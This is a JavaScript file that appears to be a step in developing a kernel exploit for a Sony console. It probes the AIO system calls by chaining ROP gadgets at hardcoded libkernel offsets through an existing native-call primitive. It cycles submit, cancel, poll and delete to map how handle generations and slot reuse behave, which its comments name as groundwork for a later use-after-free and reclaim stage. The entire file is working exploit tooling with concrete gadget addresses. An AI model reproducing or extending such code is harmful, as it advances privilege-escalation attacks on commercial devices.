// probe134 — Sony AIO ABI / lifecycle / handle-generation probe (Prolapse build step A).
//
// probe134 run 1: aio_submit_cmd/cancel/delete were all reachable, but every
// delete returned per-id 0x80020010 (EBUSY).  That is the `reqhdr->completed
// == 0` check: cancel sets the state to 4 but does not set `completed`; the
// gist calls aio_multi_poll between cancel and delete, and poll is the writer
// of `reqhdr->completed` (0x805b9e36).  So the flow is:
//
//   submit READ (pending on an idle socketpair) -> cancel -> poll -> delete
//
// The read never completes, cancel aborts it, poll sets completed, delete
// frees the object and the id-table slot.  Nine cycles should then show the
// same LIFO slot with the 3-bit generation in the handle walking:
// handle = (gen & 7) << 13 | slot.
//
// No race, no UAF, no reclaim in this probe.
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const MOV_EDI = native_context.module + 0x25b5a51;   // mov edi,[rdi]; ret
  const STORE_EDI = b + 0x2bc07;                        // mov [rsi],edi; ret

  const AIO_SUBMIT = S(0x1d5d0);   // 669 aio_submit_cmd
  const AIO_DELETE = S(0x1b630);   // 662 aio_multi_delete
  const AIO_CANCEL = S(0x1c460);   // 666 aio_multi_cancel
  const AIO_POLL = S(0x1b510);     // 664 aio_multi_poll
  const SOCKPAIR = S(0x1cb00);     // socketpair

  const N = 9;                     // initial + eight wraps
  const CMD_READ = 1;              // single mode (no 0x1000)
  const PRIO = 3;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const req = m(0x28);
  const scratch = m(0x40);
  const sv = m(8);
  const ids = m(N * 4);
  const cstates = m(N * 4);
  const states = m(N * 4);
  const errs = m(N * 4);

  write64(req + 0x00, 0);              // offset
  write64(req + 0x08, 0x1000);         // nbytes: read never completes on idle pair
  write64(req + 0x10, scratch);        // buf
  write64(req + 0x18, 0);              // unk
  write32(req + 0x20, 0);              // fd (runtime = sv[0])
  write32(req + 0x24, 0);

  const calls = [];
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });

  for (let i = 0; i < N; i++) {
    const idp = ids + i * 4;
    const cstp = cstates + i * 4;
    const stp = states + i * 4;
    const erp = errs + i * 4;

    // req.fd = sv[0]
    calls.push({ raw: [
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, req + 0x20, STORE_EDI,
    ], tag: 'fd' + i });

    // submit a single-mode READ (pending)
    calls.push({ address: AIO_SUBMIT,
      args: [CMD_READ, req, 1, PRIO, idp], tag: 'sub' + i });

    // abort it, then let poll publish reqhdr->completed
    calls.push({ address: AIO_CANCEL,
      args: [idp, 1, cstp], tag: 'can' + i });
    calls.push({ address: AIO_POLL,
      args: [idp, 1, stp], tag: 'pol' + i });

    // delete: state 3/4, completed=1, remaining=0 -> free the object/slot
    calls.push({ address: AIO_DELETE,
      args: [idp, 1, erp], tag: 'del' + i });
  }

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'sv', addr: sv, length: 8 },
    { tag: 'ids', addr: ids, length: N * 4 },
    { tag: 'cstates', addr: cstates, length: N * 4 },
    { tag: 'states', addr: states, length: N * 4 },
    { tag: 'errs', addr: errs, length: N * 4 },
  ];
  return calls;
}
